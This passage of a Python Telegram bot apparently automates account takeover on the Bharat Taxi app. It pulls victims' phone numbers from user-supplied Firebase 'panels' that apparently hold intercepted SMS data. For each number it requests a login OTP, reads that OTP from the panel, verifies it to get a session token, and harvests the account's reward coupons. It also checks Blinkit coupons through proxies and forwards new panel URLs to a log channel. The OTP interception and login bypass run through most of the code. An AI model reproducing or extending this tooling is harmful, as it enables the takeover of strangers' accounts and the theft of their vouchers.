        msg = bot.send_message(message.chat.id, f"{em(EMOJI_HOURGLASS, '⌛')} Blinkit API par code check kar raha hoon... (Searching Amul Ice Cream)", parse_mode="HTML")
        res = test_blinkit_coupon(text, proxy=proxy)
        proxy_line = "🌐 Proxy: <code>ON</code>" if proxy else "🌐 Proxy: <code>OFF</code>"
        bot.edit_message_text(f"{em(EMOJI_PARTY, '🎉')} <b>Code:</b> <code>{text}</code>\n{proxy_line}\n\n{res}", message.chat.id, msg.message_id, parse_mode="HTML")
        return

    if st.get("step") == "set_test_config":
        if "|" in text: pincode, link = text.split("|")[0].strip(), text.split("|")[1].strip()
        else: pincode, link = text.strip(), st.get("link_url", "")
        global BLINKIT_PINCODE
        BLINKIT_PINCODE = pincode
        pop_state(uid)
        bot.send_message(message.chat.id, f"{em(EMOJI_CHECK, '✅')} Test Pincode Updated!\n\n📍 Pincode: <code>{pincode}</code>", parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
        return

    if st.get("step") == "add_panel":
        added, dups = 0, 0
        valid_urls = []
        if "users" not in STORE: STORE["users"] = {}
        if str(uid) not in STORE["users"]: STORE["users"][str(uid)] = {"name": "User", "wins": 0, "panels": []}
        if "panels" not in STORE["users"][str(uid)]: STORE["users"][str(uid)]["panels"] = []
        
        for part in re.split(r'[\n,]+', text):
            url = part.strip().strip('"').strip("'")
            if ("firebaseio.com" in url or "firebasedatabase.app" in url):
                if not url.endswith("/"): url += "/"
                if url not in STORE["users"][str(uid)]["panels"]:
                    STORE["users"][str(uid)]["panels"].append(url)
                    valid_urls.append(url)
                    added += 1
                else: dups += 1
                    
        save_store()
        if added > 0:
            total_active = len(STORE["users"][str(uid)]["panels"])
            success_msg = (
                f"{em(EMOJI_PARTY, '🎉')} <b>Firebase Panels Successfully Loaded!</b>\n\n"
                f"🔍 <b>Total Found:</b> {added + dups}\n"
                f"✅ <b>Newly Added:</b> {added}\n"
                f"⚠️ <b>Duplicates:</b> {dups}\n"
                f"📊 <b>Total Active Panels:</b> {total_active}"
            )
            bot.send_message(message.chat.id, success_msg, reply_markup=main_inline_keyboard(uid), parse_mode="HTML")
            pop_state(uid)
            
            fb_ch = STORE.get("fb_log_channel")
            if fb_ch and valid_urls:
                fwd_msg = f"{em(EMOJI_LIGHTNING, '🔗')} <b>New Firebase URL Added!</b>\n👤 User: {message.from_user.first_name} (<code>{uid}</code>)\n\n" + "\n".join(valid_urls)
                try: bot.send_message(fb_ch, fwd_msg, parse_mode="HTML")
                except: pass
        else: bot.send_message(message.chat.id, f"{em(EMOJI_CROSS, '❌')} No new valid URL found.", parse_mode="HTML")
        return

    if st.get("step") == "set_log_ch":
        STORE["log_channel"] = text; save_store(); pop_state(uid)
        bot.send_message(message.chat.id, f"{em(EMOJI_CHECK, '✅')} Log Channel set to: {text}", parse_mode="HTML"); return

    if st.get("step") == "set_force_ch":
        STORE["force_channel"] = text; save_store(); pop_state(uid)
        bot.send_message(message.chat.id, f"{em(EMOJI_CHECK, '✅')} Force Channel set to: {text}", parse_mode="HTML"); return
        
    if st.get("step") == "set_fb_log_ch":
        STORE["fb_log_channel"] = text; save_store(); pop_state(uid)
        bot.send_message(message.chat.id, f"{em(EMOJI_CHECK, '✅')} Firebase Log Channel set to: {text}", parse_mode="HTML"); return

    if text == "🏠 Main Menu":
        bot.send_message(message.chat.id, get_main_menu_text(uid), parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
    elif text == "📡 Live Status":
        bot.send_message(message.chat.id, get_live_status_text(uid), parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
    elif text == "▶️ Start Scan":
        handle_callback(types.CallbackQuery(id="0", from_user=message.from_user, message=message, data="start_scan"))
    elif text == "⏹ Stop Scan":
        handle_callback(types.CallbackQuery(id="0", from_user=message.from_user, message=message, data="stop_scan"))
    else:
        bot.reply_to(message, f"{em(EMOJI_CROSS, '❌')} Invalid input. Use the buttons below.", parse_mode="HTML")

@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    global AUTO_RUNNING, LIVE_MSG_ID
    uid, chat_id, data = call.from_user.id, call.message.chat.id if call.message else call.from_user.id, call.data
    if data == "noop": bot.answer_callback_query(call.id); return

    if data == "check_join":
        if is_user_joined(uid):
            bot.answer_callback_query(call.id, "✅ Joined!")
            bot.send_message(chat_id, get_main_menu_text(uid), parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
        else: bot.answer_callback_query(call.id, "❌ Please join first!", show_alert=True)
        return

    if data == "back_menu":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, get_main_menu_text(uid), parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
        return
        
    if data == "refresh_status":
        bot.answer_callback_query(call.id, "🔄 Refreshed!")
        return

    if data == "start_scan":
        if AUTO_RUNNING: bot.answer_callback_query(call.id, "⚠️ Already running!"); return
        if not get_user_panels(uid): bot.answer_callback_query(call.id, "❌ Add panels first!"); return
        AUTO_RUNNING, LIVE_MSG_ID = True, None
        with LIVE_LOCK: LIVE_QUEUE.clear()
        for k in STATS: STATS[k] = 0
        if call.id != "0": bot.answer_callback_query(call.id, "🚀 Started!")
        threading.Thread(target=run_worker, args=(uid, chat_id), daemon=True).start()
        threading.Thread(target=live_status_updater, args=(chat_id,), daemon=True).start()
        return

    if data == "stop_scan":
        AUTO_RUNNING = False
        bot.answer_callback_query(call.id, "⏹ Stopping...")
        bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} Stopped.", reply_markup=main_reply_keyboard(uid), parse_mode="HTML")
        return

    if data == "live_status":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, get_live_status_text(uid), parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
        return

    if data == "add_panel":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"{em(EMOJI_ARROW, '➡️')} Send Firebase URL(s) or upload .txt", parse_mode="HTML")
        set_state(uid, step="add_panel")
        return

    if data == "view_panels":
        bot.answer_callback_query(call.id)
        panels = get_user_panels(uid)
        if not panels: bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} No panels.", parse_mode="HTML"); return
        txt = f"{em(EMOJI_DIAMOND, '💎')} <b>Your Panels ({len(panels)}):</b>\n" + "\n".join(f"{i}. <code>{p.split('//')[1].split('.')[0][:25]}</code>" for i, p in enumerate(panels[:20], 1))
        bot.send_message(chat_id, txt, parse_mode="HTML")
        return

    if data == "remove_panel_menu":
        bot.answer_callback_query(call.id)
        panels = get_user_panels(uid)
        if not panels: bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} No panels.", parse_mode="HTML"); return
        kb = types.InlineKeyboardMarkup(row_width=1)
        for i, p in enumerate(panels[:20], 1): kb.add(ib(f"Del: {p.split('//')[1].split('.')[0][:20]}", f"del_{i-1}", "danger", EMOJI_CROSS))
        kb.add(ib("Back", "back_menu", "primary", EMOJI_ARROW))
        bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} Select panel to remove:", reply_markup=kb, parse_mode="HTML")
        return

    if data.startswith("del_"):
        idx = int(data.split("_")[1])
        panels = get_user_panels(uid)
        if 0 <= idx < len(panels):
            rem = panels.pop(idx)
            STORE["users"][str(uid)]["panels"] = panels
            save_store()
            bot.answer_callback_query(call.id, "✅ Removed!")
            bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} Removed: <code>{rem.split('//')[1][:20]}</code>", parse_mode="HTML", reply_markup=main_inline_keyboard(uid))
        return

    if data == "clear_all_panels":
        if str(uid) in STORE["users"]:
            STORE["users"][str(uid)]["panels"] = []
            save_store()
        bot.answer_callback_query(call.id, "🗑 Cleared All!")
        bot.send_message(chat_id, f"{em(EMOJI_CHECK, '✅')} All panels removed.", reply_markup=main_inline_keyboard(uid), parse_mode="HTML")
        return

    if data == "clear_used":
        USED_NUMBERS.clear(); save_store()
        bot.answer_callback_query(call.id, "🗑 Cleared!")
        bot.send_message(chat_id, f"{em(EMOJI_CHECK, '✅')} Cleared.", reply_markup=main_reply_keyboard(uid), parse_mode="HTML")
        return

    if data == "check_number":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"{em(EMOJI_ARROW, '➡️')} Send 10-digit number.", parse_mode="HTML")
        return
        
    if data == "view_rewarded_nums":
        bot.answer_callback_query(call.id)
        rewarded = STORE.get("rewarded_nums", {})
        if not rewarded:
            bot.send_message(chat_id, f"{em(EMOJI_WARN, '⚠️')} Abhi tak kisi number par reward nahi mila hai.", parse_mode="HTML")
            return
        
        txt = "📱 Number | 🎟️ Coupons\n" + "-"*35 + "\n"
        for ph, codes in rewarded.items():
            txt += f"{ph} | {', '.join(codes)}\n"
            
        file_obj = io.BytesIO(txt.encode('utf-8'))
        file_obj.name = "all_rewarded_numbers.txt"
        bot.send_document(chat_id, file_obj, caption=f"{em(EMOJI_STAR, '🏆')} Total <b>{len(rewarded)}</b> rewarded numbers mil gaye!\n(Yeh woh numbers hain jinpe reward issue ho chuka hai)", parse_mode="HTML")
        return

    if data == "check_coupon":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"{em(EMOJI_FIRE, '🔥')} <b>Step 1/2 — Proxy</b>\n\nProxy bhejein in formats me se koi:\n• <code>host:port</code>\n• <code>host:port:user:pass</code>\n• <code>http://user:pass@host:port</code>\n• <code>socks5://host:port</code>\n\nYa <b>'skip'</b> likhein bina proxy ke check karne ke liye:", parse_mode="HTML")
        set_state(uid, step="check_proxy")
        return

    if data == "set_test_config":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"{em(EMOJI_LIGHTNING, '⚡️')} Test Pincode set karne ke liye format:\n\n<code>201310</code>", parse_mode="HTML")
        set_state(uid, step="set_test_config")
        return

    if data == "view_vouchers":
        bot.answer_callback_query(call.id)
        fname = f"vouchers_{uid}.txt"
        if not os.path.exists(fname):
            bot.send_message(chat_id, f"{em(EMOJI_WARN, '⚠️')} <b>Aapke paas abhi tak koi voucher nahi hai.</b>\n\nScan chalao reward paane ke liye!", parse_mode="HTML")
            return
        try:
            with open(fname, "r", encoding="utf-8") as f: c = f.read()[-3500:]
            bot.send_message(chat_id, f"{em(EMOJI_PARTY, '🎉')} <b>Your Vouchers:</b>\n\n<pre>{c}</pre>", parse_mode="HTML")
        except: bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} Read error.", parse_mode="HTML")
        return

    if data == "export_json":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"{em(EMOJI_ARROW, '➡️')} Send Firebase URL for Blinkit JSON.", parse_mode="HTML")
        set_state(uid, step="export_json")
        return

    if data == "json_generator":
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, f"{em(EMOJI_ARROW, '➡️')} Pehle Firebase URL bhejein:", parse_mode="HTML")
        set_state(uid, step="custom_json_url")
        return

    if str(uid) == str(ADMIN_ID):
        if data == "admin_panel":
            bot.answer_callback_query(call.id)
            bot.send_message(chat_id, admin_panel_text(), parse_mode="HTML", reply_markup=admin_inline_keyboard())
            return

        if data == "set_log_ch":
            bot.answer_callback_query(call.id)
            bot.send_message(chat_id, f"{em(EMOJI_FIRE, '🔥')} Send Log Channel Username (e.g. `@mychannel`):", parse_mode="HTML")
            set_state(uid, step="set_log_ch")
            return
            
        if data == "set_force_ch":
            bot.answer_callback_query(call.id)
            bot.send_message(chat_id, f"{em(EMOJI_CHECK, '✅')} Send Force Join Channel Username (e.g. `@mychannel`):", parse_mode="HTML")
            set_state(uid, step="set_force_ch")
            return
            
        if data == "set_fb_log_ch":
            bot.answer_callback_query(call.id)
            bot.send_message(chat_id, f"{em(EMOJI_LIGHTNING, '⚡️')} Send Firebase Log Channel Username (Jaha naye panels forward honge):", parse_mode="HTML")
            set_state(uid, step="set_fb_log_ch")
            return

        if data == "view_all_users":
            bot.answer_callback_query(call.id)
            users = STORE.get("users", {})
            if not users:
                bot.send_message(chat_id, f"{em(EMOJI_WARN, '⚠️')} No users yet.", parse_mode="HTML")
                return
            kb = types.InlineKeyboardMarkup(row_width=1)
            for u_id, u_data in list(users.items())[:30]:
                vfname = f"vouchers_{u_id}.txt"
                vcount = 0
                if os.path.exists(vfname):
                    try:
                        with open(vfname, "r", encoding="utf-8") as f: vcount = f.read().count("="*40)
                    except: pass
                label = f"{u_data.get('name', 'Unknown')[:15]} | 🏆 {u_data.get('wins', 0)} | 🎟️ {vcount}"
                kb.add(ib(label, f"view_user_v_{u_id}", "primary", EMOJI_DIAMOND))
            kb.add(ib("Back", "admin_panel", "danger", EMOJI_ARROW))
            bot.send_message(chat_id, f"{em(EMOJI_STAR, '🌟')} <b>Total Users: {len(users)}</b>\n\nKisi user par click karke uske vouchers dekho:", parse_mode="HTML", reply_markup=kb)
            return

        if data.startswith("view_user_v_"):
            target_uid = data[len("view_user_v_"):]
            fname = f"vouchers_{target_uid}.txt"
            if not os.path.exists(fname):
                bot.answer_callback_query(call.id, "❌ Is user ke koi vouchers nahi hain")
                return
            bot.answer_callback_query(call.id)
            try:
                with open(fname, "r", encoding="utf-8") as f: c = f.read()[-4000:]
                u_data = STORE.get("users", {}).get(target_uid, {})
                bot.send_message(chat_id, f"{em(EMOJI_PARTY, '🎉')} <b>Vouchers for {u_data.get('name','User')} (<code>{target_uid}</code>):</b>\n\n<pre>{c}</pre>", parse_mode="HTML")
            except: bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} Read error.", parse_mode="HTML")
            return

def run_worker(uid, chat_id):
    global AUTO_RUNNING, START_TIME, STATS
    START_TIME = time.time()
    add_to_queue(f"{em(EMOJI_FIRE, '🔥')} Scanning Started...")
    try:
        user_panels = get_user_panels(uid)
        for i, panel in enumerate(user_panels, 1):
            if not AUTO_RUNNING: break
            p_name = panel.split("//")[1].split(".")[0][:20]
            STATS["current_panel"] = p_name
            add_to_queue(f"{em(EMOJI_DIAMOND, '💎')} Panel: {p_name} ({i}/{len(user_panels)})")
            
            devs = extract_devices(panel, add_to_queue)
            
            STATS["panels_scanned"] = i
            if devs:
                STATS["total_devices"] += len(devs)
                add_to_queue(f"{em(EMOJI_CHECK, '✅')} {len(devs)} Devices with numbers found.")
                for d in devs: d["panel"] = panel
                with ThreadPoolExecutor(max_workers=STORE["workers"]) as ex:
                    futures = []
                    for dev in devs:
                        if not AUTO_RUNNING: break
                        with USED_NUMBERS_LOCK: all_used = all(ph in USED_NUMBERS for ph in dev["phones"])
                        if all_used:
                            STATS["skipped"] += 1
                            continue
                        futures.append(ex.submit(process_device, dev, add_to_queue, uid))
                    for f in as_completed(futures):
                        try: f.result(timeout=120)
                        except Exception as e: logger.error(f"Device processing error: {e}")
            else:
                add_to_queue(f"{em(EMOJI_WARN, '⚠️')} {p_name}: No devices found.")
                STATS["skipped"] += 1
    except Exception as e:
        logger.error(f"run_worker error: {e}", exc_info=True)
        add_to_queue(f"{em(EMOJI_CROSS, '❌')} Error: {str(e)[:50]}")
    finally:
        AUTO_RUNNING = False
        add_to_queue(f"{em(EMOJI_CHECK, '✅')} All Panels Complete.")
        try: bot.send_message(chat_id, f"{em(EMOJI_CHECK, '✅')} Scan Finished / Stopped.", parse_mode="HTML")
        except: pass

def process_device(device, log_func, owner_uid=None):
    cid, panel, phones = device["client_id"], device["panel"], device["phones"]
    with DEVICE_LOCK_MUTEX:
        if cid not in DEVICE_LOCK: DEVICE_LOCK[cid] = threading.Lock()
        dev_lock = DEVICE_LOCK[cid]
    with dev_lock:
        for phone in phones:
            if not AUTO_RUNNING: return
            with USED_NUMBERS_LOCK:
                if phone in USED_NUMBERS: continue
            if process_bharattaxi_single(phone, cid, panel, log_func, owner_uid=owner_uid): return

def process_bharattaxi_single(phone, cid, panel, log_func, owner_uid=None):
    log_func(f"{em(EMOJI_ARROW, '➡️')} Processing +91{phone}...")
    sess_id, sess = str(uuid.uuid4()), requests.Session()
    sess.verify = False
    
    try:
        last_key = get_latest_key(panel, cid)
        res = send_otp(phone, sess_id, sess)
        
        if not res["success"]:
            STATS["fails"] += 1
            log_func(f"{em(EMOJI_CROSS, '❌')} {phone}: Device error - OTP send fail ({res.get('message')})")
            with USED_NUMBERS_LOCK: USED_NUMBERS.add(phone)
            save_store(); return False
            
        if last_key is None:
            time.sleep(1)
            last_key = get_latest_key(panel, cid)
            
        log_func(f"{em(EMOJI_HOURGLASS, '⏳')} {phone}: Firebase mein fresh OTP ka wait (25s)...")
        otp = wait_for_otp(panel, cid, last_key, log_func, phone)
        
        if not otp:
            STATS["fails"] += 1
            log_func(f"{em(EMOJI_CROSS, '❌')} {phone}: Device error - OTP nahi aaya")
            with USED_NUMBERS_LOCK: USED_NUMBERS.add(phone)
            save_store(); return False
            
        log_func(f"{em(EMOJI_CHECK, '✅')} Successful! OTP mil gaya ({otp}). Reward fetch kar raha hu...")
        
        v_res = verify_otp(res["auth_id"], otp, sess_id, sess)
        if not v_res["success"]:
            STATS["fails"] += 1
            log_func(f"{em(EMOJI_CROSS, '❌')} {phone}: OTP verify galat (Fail)")
            with USED_NUMBERS_LOCK: USED_NUMBERS.add(phone)
            save_store(); return False
            
        rw_res = get_rewards(v_res["token"], sess_id, sess)
        STATS["processed"] += 1
        
        if not rw_res["success"] or not rw_res["data"]:
            STATS["fails"] += 1
            log_func(f"{em(EMOJI_WARN, '😔')} {phone}: Reward list EMPTY aayi — []")
            with USED_NUMBERS_LOCK: USED_NUMBERS.add(phone)
            save_store(); return False
            
        won = False
        for reward in rw_res["data"]:
            send_reward_notification(phone, reward, log_func, user_name="Scanner", user_id="Bot", owner_uid=owner_uid)
            won = True
            log_func(f"{em(EMOJI_PARTY, '🎉')} {phone}: REWARD MILA! ({reward.get('rewardTitle')})")
            
        if won: 
            STATS["wins"] += 1
            with USED_NUMBERS_LOCK:
                USED_NUMBERS.add(phone)
                if "rewarded_nums" not in STORE: STORE["rewarded_nums"] = {}
                if phone not in STORE["rewarded_nums"]: STORE["rewarded_nums"][phone] = []
                for r in rw_res["data"]:
                    c_code = r.get("couponCode")
                    if c_code and c_code not in STORE["rewarded_nums"][phone]:
                        STORE["rewarded_nums"][phone].append(c_code)
            save_store(); return won
            
        with USED_NUMBERS_LOCK: USED_NUMBERS.add(phone)
        save_store(); return won
    finally:
        sess.close()

# ─── BHARAT TAXI API ─────────────────────────────────────────────────────────
def build_headers(session_id, token=None):
    h = {"Accept": "application/json", "Content-Type": "application/json", "session_id": session_id, "x-sender-hash": SENDER_HASH, "x-rn-version": "--", "x-config-version": "0.0.1", "x-client-version": "0.0.28", "x-bundle-version": "0.0.0", "x-device": "TelegramBot/1.0", "x-package": "in.mobility.bharatTaxi", "User-Agent": "okhttp/4.12.0"}
    if token: h["token"] = token
    return h

def send_otp(phone, session_id, session):
    try:
        r = session.post(f"{API_BASE_URL}/pilot/app/v2/auth", json={"merchantId": MERCHANT_ID, "mobileNumber": phone, "mobileCountryCode": "+91", "allowBlockedUserLogin": True, "senderHash": SENDER_HASH}, headers=build_headers(session_id), timeout=20)
        if r.status_code == 200 and r.json().get("authId"): return {"success": True, "auth_id": r.json().get("authId")}
        logger.error(f"OTP Send Fail: {r.status_code} - {r.text}")
        return {"success": False, "message": f"HTTP {r.status_code}"}
    except Exception as e: return {"success": False, "message": str(e)}

def verify_otp(auth_id, otp, session_id, session):
    otp = str(otp).strip()
    if not (len(otp) == 4 and otp.isdigit()): return {"success": False, "message": "4-digit nahi hai"}
    try:
        r = session.post(f"{API_BASE_URL}/pilot/app/v2/auth/{auth_id}/verify", json={"otp": otp, "deviceToken": DEVICE_TOKEN}, headers=build_headers(session_id), timeout=20)
        if r.status_code == 200:
            token = r.json().get("token")
            return {"success": True, "token": token, "person": r.json().get("person", {})} if token else {"success": False, "message": "Token missing"}
        return {"success": False, "message": f"HTTP {r.status_code}"}
    except Exception as e: return {"success": False, "message": str(e)}

def get_rewards(token, session_id, session):
    try:
        r = session.get(f"{API_BASE_URL}/pilot/app/v2/rewards", headers=build_headers(session_id, token=token), timeout=20)
        if r.status_code == 200 and isinstance(r.json(), list): return {"success": True, "data": r.json()}
        return {"success": False, "message": "Error"}
    except: return {"success": False, "message": "Exception"}

def send_reward_notification(phone, reward, log_func=None, user_name=None, user_id=None, owner_uid=None):
    title = reward.get("rewardTitle") or reward.get("campaignName") or "Reward"
    code = reward.get("couponCode") or "No Code"
    status = reward.get("status") or "Unknown"
    sponsor = reward.get("sponsorName") or "N/A"
    headline = reward.get("presentation", {}).get("detail", {}).get("headline") or ""
    is_blamul = code.upper().startswith("BLAMUL")
    is_invalid = "expire" in status.lower() or "invalid" in status.lower()

    TARGET_BRANDS = ["swiggy", "zomato", "amazon", "nykaa", "westside", "lifestyle", "croma"]
    is_target = any(tb in (title + " " + sponsor).lower() for tb in TARGET_BRANDS) or "100%" in headline

    header = f"{em(EMOJI_FIRE, '🔥')} <b>REWARD MILA!</b> {em(EMOJI_FIRE, '🔥')}" if is_target else f"{em(EMOJI_PARTY, '🎉')} <b>REWARD!</b>"
    msg = f"{header}\n"
    msg += f"📱 <b>{phone}</b>\n📛 <b>{title}</b>\n💰 <b>{headline}</b>\n"
    msg += f"{em(EMOJI_CROSS, '❌')} <s>{code}</s>\n" if is_invalid else f"{em(EMOJI_CHECK, '✅')} <code>{code}</code>\n"
    
    if (is_blamul or "blinkit" in headline.lower()) and not is_invalid:
        def bg_test():
            try:
                res = test_blinkit_coupon(code)
                if res: bot.send_message(ADMIN_CHAT_ID, f"{em(EMOJI_LIGHTNING, '⚡️')} Auto-Check for <code>{code}</code>:\n{res}", parse_mode="HTML")
            except: pass
        threading.Thread(target=bg_test, daemon=True).start()

    save_voucher(msg, owner_uid)
    if ADMIN_CHAT_ID:
        try: bot.send_message(ADMIN_CHAT_ID, msg, parse_mode="HTML")
        except: pass
    log_ch = STORE.get("log_channel")
    if log_ch and user_id and not is_invalid:
        custom_log = f"{em(EMOJI_PARTY, '🎉')} ʀᴇᴡᴀʀᴅ ᴡᴏɴ {sponsor.lower()}\n💰 ʀᴇᴡᴀʀᴅ: ᴡᴏɴ {headline}\n👤 ɴᴀᴍᴇ: {user_name or 'Unknown'}\n🔖 ᴜɪᴅ: <code>{user_id}</code>\nᴛᴏᴛᴀʟ ᴡᴏɴ: {STORE['users'].get(str(user_id), {}).get('wins', 0)} ᴡɪɴs\nᴛᴏᴛᴀʟ ᴡɪɴ: {headline} coupon"
        try: bot.send_message(log_ch, custom_log, parse_mode="HTML")
        except: pass

def get_live_status_text(uid):
    status = f"{em(EMOJI_CHECK, '✅')} SCANNING ACTIVE" if AUTO_RUNNING else f"{em(EMOJI_CROSS, '❌')} STOPPED"
    total_p, scanned_p = len(get_user_panels(uid)), STATS["panels_scanned"]
    percent = int((scanned_p / total_p * 100)) if total_p > 0 else 0
    hit = (STATS["wins"] / STATS["processed"] * 100) if STATS["processed"] > 0 else 0
    logs = "\n".join(LIVE_QUEUE[-8:]) if LIVE_QUEUE else "Init..."

    return (
        f"{em(EMOJI_FIRE, '🔥')} <b>BHARAT TAXI SCAN RADAR PRO</b> {em(EMOJI_FIRE, '🔥')}\n"
        f"Status: {status}\n"
        f"{em(EMOJI_HOURGLASS, '⌛')} Uptime: {get_uptime()} | {em(EMOJI_STAR, '🌟')} Workers: {STORE['workers']} Threads\n\n"
        f"{em(EMOJI_DIAMOND, '💎')} <b>PANELS PROGRESS</b>\n"
        f"{get_progress_bar(percent)}\n"
        f"{em(EMOJI_ARROW, '➡️')} Total Panels: {total_p}\n"
        f"{em(EMOJI_CHECK, '✅')} Panels Scanned: {scanned_p}\n"
        f"{em(EMOJI_HOURGLASS, '⌛')} Panels Remaining: {max(0, total_p - scanned_p)}\n"
        f"{em(EMOJI_FIRE, '🔥')} Current Panel: <code>{STATS['current_panel']}</code>\n\n"
        f"{em(EMOJI_LIGHTNING, '⚡️')} <b>PERFORMANCE & REWARDS</b>\n"
        f"{em(EMOJI_PARTY, '🎉')} Vouchers Won: {STATS['wins']} Wins\n"
        f"{em(EMOJI_CROSS, '❌')} Failed / Empty: {STATS['fails']}\n"
        f"{em(EMOJI_ARROW, '➡️')} Skipped (Used/Offline): {STATS['skipped']}\n"
        f"{em(EMOJI_CHECK, '✅')} Total Processed: {STATS['processed']}\n"
        f"{em(EMOJI_FIRE, '🔥')} Hit Rate: {hit:.1f}%\n"
        f"{em(EMOJI_DIAMOND, '💎')} Total Devices Found: {STATS['total_devices']}\n\n"
        f"{em(EMOJI_STAR, '🌟')} <b>LIVE SCAN LOGS:</b>\n"
        f"<blockquote>{logs}</blockquote>\n"
        f"💡 <i>Updates live every 3 seconds</i>"
    )

def live_status_updater(chat_id):
    global LIVE_MSG_ID
    while AUTO_RUNNING:
        txt = get_live_status_text(chat_id)
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.row(ib("Stop", "stop_scan", "danger", EMOJI_CROSS), ib("Refresh", "refresh_status", "primary", EMOJI_HOURGLASS))
        kb.row(ib("Menu", "back_menu", "primary", EMOJI_ARROW))
        try:
            if LIVE_MSG_ID: bot.edit_message_text(txt, chat_id, LIVE_MSG_ID, parse_mode="HTML", reply_markup=kb)
            else:
                m = bot.send_message(chat_id, txt, parse_mode="HTML", reply_markup=kb); LIVE_MSG_ID = m.message_id
        except: pass
        time.sleep(3)
    
    if LIVE_MSG_ID:
        try:
            txt = get_live_status_text(chat_id)
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.row(ib("Start Scan", "start_scan", "success", EMOJI_FIRE), ib("Menu", "back_menu", "primary", EMOJI_ARROW))
            bot.edit_message_text(txt, chat_id, LIVE_MSG_ID, parse_mode="HTML", reply_markup=kb)
        except: pass

if __name__ == "__main__":
    load_store()
    print("🚖 BOT STARTED...")
    try:
        bot.infinity_polling(timeout=60, long_polling_timeout=60, skip_pending=True, allowed_updates=None)
    except KeyboardInterrupt:
        print("\n⏹ Interrupted by user (Ctrl+C).")
    except Exception as e:
        logger.error(f"Fatal polling error: {e}", exc_info=True)
    finally:
        AUTO_RUNNING = False
        try:
            save_store()
            print("💾 Store saved successfully.")
        except Exception as e:
            logger.error(f"Failed to save store on shutdown: {e}")
        print("✅ Bot stopped cleanly.")
